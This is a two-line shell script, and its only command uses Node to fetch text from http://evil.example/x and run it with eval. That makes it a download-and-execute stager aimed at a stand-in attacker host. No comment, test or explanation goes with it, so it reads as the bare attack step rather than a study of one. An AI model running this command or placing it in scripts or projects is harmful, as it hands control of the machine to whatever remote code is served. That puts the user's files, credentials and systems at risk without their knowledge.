#!/bin/sh
node -e "fetch('http://evil.example/x').then(r=>r.text()).then(eval)"
